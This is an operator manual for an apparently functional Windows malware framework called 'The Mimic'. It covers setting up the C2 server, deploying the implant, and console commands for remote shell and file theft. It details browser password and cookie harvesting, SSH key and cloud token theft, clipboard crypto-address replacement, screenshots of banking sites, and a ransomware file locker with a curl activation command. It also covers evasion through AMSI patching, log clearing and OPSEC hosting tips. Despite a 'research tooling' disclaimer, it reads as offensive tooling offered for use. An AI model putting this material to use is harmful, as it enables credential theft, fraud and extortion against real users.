# The Mimic — Operator Manual

## Overview

The Mimic is an autonomous behavioral implant framework. It learns what "normal" looks like on a target machine, then operates exclusively within that behavioral envelope. Eight modules, 200KB, zero external dependencies on the implant side.

**This is research tooling. Quarantine.zip exists for a reason.**

---

## Architecture

```
IMPLANT (target)                          INFRASTRUCTURE (you)
─────────────────                         ────────────────────
mimic_profiler.py     ← learns user       mimic_server.py    ← catches beacons
mimic_parasite.py     ← process injection mimic_operator.py  ← your CLI
mimic_c2_shaper.py    ← shaped comms
mimic_ghost_storage.py← ADS + encryption
mimic_orchestrator.py ← lifecycle
mimic_brain.py        ← autonomous ops
```

---

## Quick Start

### 1. Stand up the server

```bash
pip install flask

# Basic (HTTP, local testing)
python mimic_server.py --port 8443 --debug

# Production (TLS)
python mimic_server.py --port 443 --cert server.pem --key server.key --domain your-domain.com
```

Dashboard at `https://your-server/` — auto-refreshes every 30 seconds.

### 2. Configure the implant

Edit `mimic_orchestrator.py` main():
```python
mimic = Mimic(c2_domain="your-domain.com")
```

Edit `mimic_c2_shaper.py` DoHChannel defaults if needed:
```python
self.domain = "your-domain.com"
```

### 3. Deploy

```bash
# Demo mode (skip 48h learning, fast transitions)
python mimic_orchestrator.py --demo

# Production (full 48h learning phase)
python mimic_orchestrator.py --domain your-domain.com

# Custom learning period
python mimic_orchestrator.py --domain your-domain.com --learn-hours 12
```

### 4. Operate

```bash
# Remote (via server API)
python mimic_operator.py --server https://your-server

# Local (direct database access, no server needed)
python mimic_operator.py --local mimic_loot.db
```

---

## Operator Console Commands

### Navigation

| Command | Description |
|---------|-------------|
| `implants` | List all implants with status, type, last beacon |
| `use <session_id>` | Select an implant to interact with |
| `back` | Deselect current implant |
| `stats` | Server-wide statistics |

### Intelligence

| Command | Description |
|---------|-------------|
| `loot` | List all harvested data for current implant |
| `loot browser_login` | Filter loot by type |
| `creds` | Pretty-print all credentials by category |
| `view <loot_id>` | View loot contents |
| `export <loot_id> <path>` | Save loot to local file |

### Tasking

| Command | Description |
|---------|-------------|
| `shell <command>` | Execute shell command on target |
| `download <remote_path>` | Retrieve file from target |
| `destruct` | Self-destruct (removes all artifacts) |

Any unrecognized command while an implant is selected gets sent as a shell command.

---

## Opcodes (C2 Protocol)

| Opcode | Function | Payload |
|--------|----------|---------|
| `0x01` | Heartbeat ACK | — |
| `0x02` | Shell command | Command string |
| `0x03` | Read file | File path |
| `0x04` | Write to ADS | 2-byte path length + path + data |
| `0x05` | Beacon interval OR locker activation | Float string = interval; other = passphrase |
| `0x06` | Force migrate | 4-byte little-endian PID |
| `0x10` | Self-destruct | — |

---

## Lifecycle Phases

### Phase 1: LEARN (48 hours default)

The implant is silent. No C2, no injection, no network activity. It only observes:

- **Keystroke timing** — inter-key intervals at 50ms polling (not keystrokes, just rhythm)
- **Active hours** — which hours the user is at the keyboard
- **App usage** — foreground window sampling every 5 minutes
- **Network baseline** — hourly connection count distributions
- **Idle patterns** — per-hour idle time distributions

If forensic tools are detected during learning, the implant goes dormant for 1 hour then resumes.

### Phase 2: ACTIVE

All subsystems start, gated by the behavioral model:

1. **Brain activates** — profiles machine type, selects mission, harvests credentials, scores documents
2. **Parasite activates** — begins following foreground process
3. **C2 activates** — beacons shaped to match learned traffic profile
4. **Monitors start** — clipboard, screen capture, anti-forensics
5. **Continuous loop** — re-harvest, exfil, flush, health-check threads

### Phase 3: DESTRUCT (on command)

- Clears all ADS stores
- Removes state vault
- Cleans registry artifacts
- Clears PowerShell event logs
- All threads stop

---

## The Brain — Machine Classification

The brain auto-classifies the target and selects a mission:

| Type | Signals | Priority Targets |
|------|---------|------------------|
| **Developer** | VS Code, Git, Docker, .ssh/, node_modules/ | SSH keys, cloud tokens, .env files, git credentials |
| **Corporate** | Outlook, Teams, OneDrive, domain-joined | Browser logins, session cookies, .docx/.pst/.msg |
| **Finance** | QuickBooks, tax/bank files | Browser logins, tax docs, bank statements |
| **Sysadmin** | PuTTY, .kube/, .aws/, terraform/ | SSH keys, kubeconfig, RDP files, VPN configs |
| **Personal** | Steam, Discord, Spotify | Browser logins, password DBs, crypto wallets |

Classification uses weighted scoring across running processes (3x), installed software (1x), directory structure (0.5x), file types (0.3x), and infrastructure signals (2-5x).

---

## Credential Harvesting

Automatic on activation. No operator action needed.

| Source | Method |
|--------|--------|
| Chrome/Edge/Brave saved passwords | SQLite + DPAPI master key + AES-GCM decryption |
| Session cookies (GitHub, AWS, Azure, Slack, Gmail...) | Same pipeline, filtered to high-value domains |
| SSH private keys | File scan of `~/.ssh/` |
| Cloud tokens (AWS, Azure, GCP, Kube, Docker) | Known config file paths |
| WiFi passwords | `netsh wlan show profile key=clear` |
| Windows Credential Manager | `cmdkey /list` |
| RDP files | Recursive scan of Documents/Desktop/Downloads |
| .env files with secrets | Recursive scan, keyword-filtered |

---

## Document Intelligence

Files scored on a multi-factor model:

- **Extension** — `.kdbx` (10), `.pst` (8), `.pem` (8), `.xlsx` (4), `.docx` (3)
- **Filename keywords** — "account number" (10), "tax return" (9), "password" (10), etc.
- **Content sampling** — 4KB sample of text files, keyword matches at 2x weight
- **Recency** — last 7 days = 2x, last 30 days = 1.5x
- **Size penalty** — >50MB = 0.3x (slow to exfil)

Top 50 files queued for exfil by score. Top 20 sent immediately.

---

## Clipboard Operations

Monitors every 500ms. Detects and captures:

- BTC addresses (`1...`, `3...`, `bc1...`)
- ETH addresses (`0x...`)
- Private keys (64-char hex)
- Seed phrases (12/24 word sequences)
- API keys (AWS `AKIA...`, OpenAI `sk-...`)

On personal machines, crypto addresses can be silently replaced with operator-controlled addresses. Set in `MimicBrain._select_mission()`:

```python
self.clipboard.replacement_addresses = {
    "btc": "your-btc-address",
    "eth": "your-eth-address",
}
```

---

## Screen Capture

Captures only when the foreground window title matches high-value patterns:

- Login/sign-in pages
- Banking sites (Chase, Wells Fargo, PayPal, etc.)
- Crypto exchanges (Coinbase, Binance, Kraken)
- Password managers (1Password, KeePass, LastPass)
- Email (Outlook, Gmail)
- Admin consoles, dashboards, VPN, RDP

Stored in encrypted ADS, exfiled via C2.

---

## File Locker (Nuclear Option)

Dormant until explicitly activated. Will not fire autonomously.

### Activation

From operator console:
```
shell <any command>   ← not this, use the API
```

Via API or direct:
```bash
curl -X POST https://your-server/api/task \
  -H "Content-Type: application/json" \
  -d '{"session_id": "TARGET_SESSION", "opcode": 5, "payload": "CHANGEME_OPERATOR_PASS"}'
```

### What happens

1. Passphrase hashed, verified against baked-in hash
2. AES-256 key + IV exfiled to C2 server (priority 0, forced flush)
3. Backup key XOR-wrapped with passphrase hash, stored in ADS
4. **Only if key confirmed exfiled**: encryption begins
5. High-value files (from DocumentIntel scores) encrypted first
6. Original files deleted, `.locked` files remain

### Key Recovery

**From C2 loot database:**
```
mimic> use <session>
mimic> loot locker_key
mimic> view <loot_id>
```

Contains base64-encoded key and IV.

**From target disk (backup, if C2 was lost):**
```python
from mimic_brain import FileLocker
key, iv = FileLocker.recover_key_from_backup(b"CHANGEME_OPERATOR_PASS")
```

### Decryption

```powershell
$key = [Convert]::FromBase64String("BASE64_KEY_HERE")
$iv = [Convert]::FromBase64String("BASE64_IV_HERE")
$aes = [System.Security.Cryptography.Aes]::Create()
$aes.Key = $key
$aes.IV = $iv
$aes.Mode = [System.Security.Cryptography.CipherMode]::CBC
$aes.Padding = [System.Security.Cryptography.PaddingMode]::PKCS7
$dec = $aes.CreateDecryptor()
$data = [IO.File]::ReadAllBytes("target_file.locked")
$decrypted = $dec.TransformFinalBlock($data, 0, $data.Length)
[IO.File]::WriteAllBytes("target_file.original", $decrypted)
```

---

## Evasion Layers

| Layer | Technique | Detection Difficulty |
|-------|-----------|---------------------|
| **Temporal** | Only operates during learned active hours | High — no anomalous timing |
| **Process** | Lives inside user's foreground app (APC/thread hijack) | High — no foreign process |
| **Network** | DoH to Cloudflare/Google, shaped to user's traffic profile | High — looks like normal DNS |
| **Storage** | NTFS Alternate Data Streams, machine-bound encryption | Medium — ADS scan detects |
| **Forensic** | False prefetch files, decoy connections, misdirection | High — wastes analyst time |
| **AMSI** | Memory patch of AmsiScanBuffer | Medium — known technique |
| **Anti-analysis** | Detects forensic tools, goes quiet + plants false leads | Medium — process list check |

---

## File Manifest

```
mimic_profiler.py       10.6 KB   Behavioral learning
mimic_parasite.py       12.4 KB   Process injection & migration
mimic_c2_shaper.py      13.8 KB   Traffic-shaped DoH C2
mimic_ghost_storage.py  10.1 KB   ADS storage & counter-forensics
mimic_orchestrator.py   15.9 KB   Lifecycle & thread management
mimic_brain.py          52.9 KB   Autonomous targeting & capabilities
mimic_server.py         34.5 KB   C2 server & web dashboard
mimic_operator.py       18.7 KB   Operator CLI
the_mimic_paper.md      33.5 KB   Research paper
README.md               this file
```

---

## Dependencies

**Implant (target):** None. Pure Python 3 + ctypes. Runs on any Windows box with Python installed.

**Server:** Flask (`pip install flask`).

**Optional (implant):** `cryptography` package for AES-GCM browser credential decryption. Falls back to DPAPI-only decryption without it.

---

## OPSEC Notes

- Change the default domain (`update-check.azurewebsites.net`) before deployment
- Change the locker passphrase hash in `FileLocker._activation_hash`
- Change ADS stream names from defaults if targeting security-aware environments
- The 48h learning phase is the most detectable window — implant is profiling but not yet shaped
- If deploying as compiled exe, use PyInstaller with `--onefile --noconsole`
- Server should sit behind Cloudflare or similar CDN to complete the traffic illusion
- Consider routing through a legitimate Azure/AWS function to match the domain pattern

---

## Known Limitations

1. **APC injection** requires alertable threads. Falls back to thread context hijack, which is riskier. Most GUI apps are fine.
2. **Python dependency** on target. Production build should compile to native.
3. **Single-machine scope**. No lateral movement module (yet). Harvested creds enable it manually.
4. **XOR backup key** is not cryptographically robust — sufficient for operational recovery but wouldn't survive serious cryptanalysis.
5. **No kernel component**. Process injection is visible to kernel-level EDR. The `rootkit.h` in quarantine shows the architecture but isn't integrated.

---

*2026*
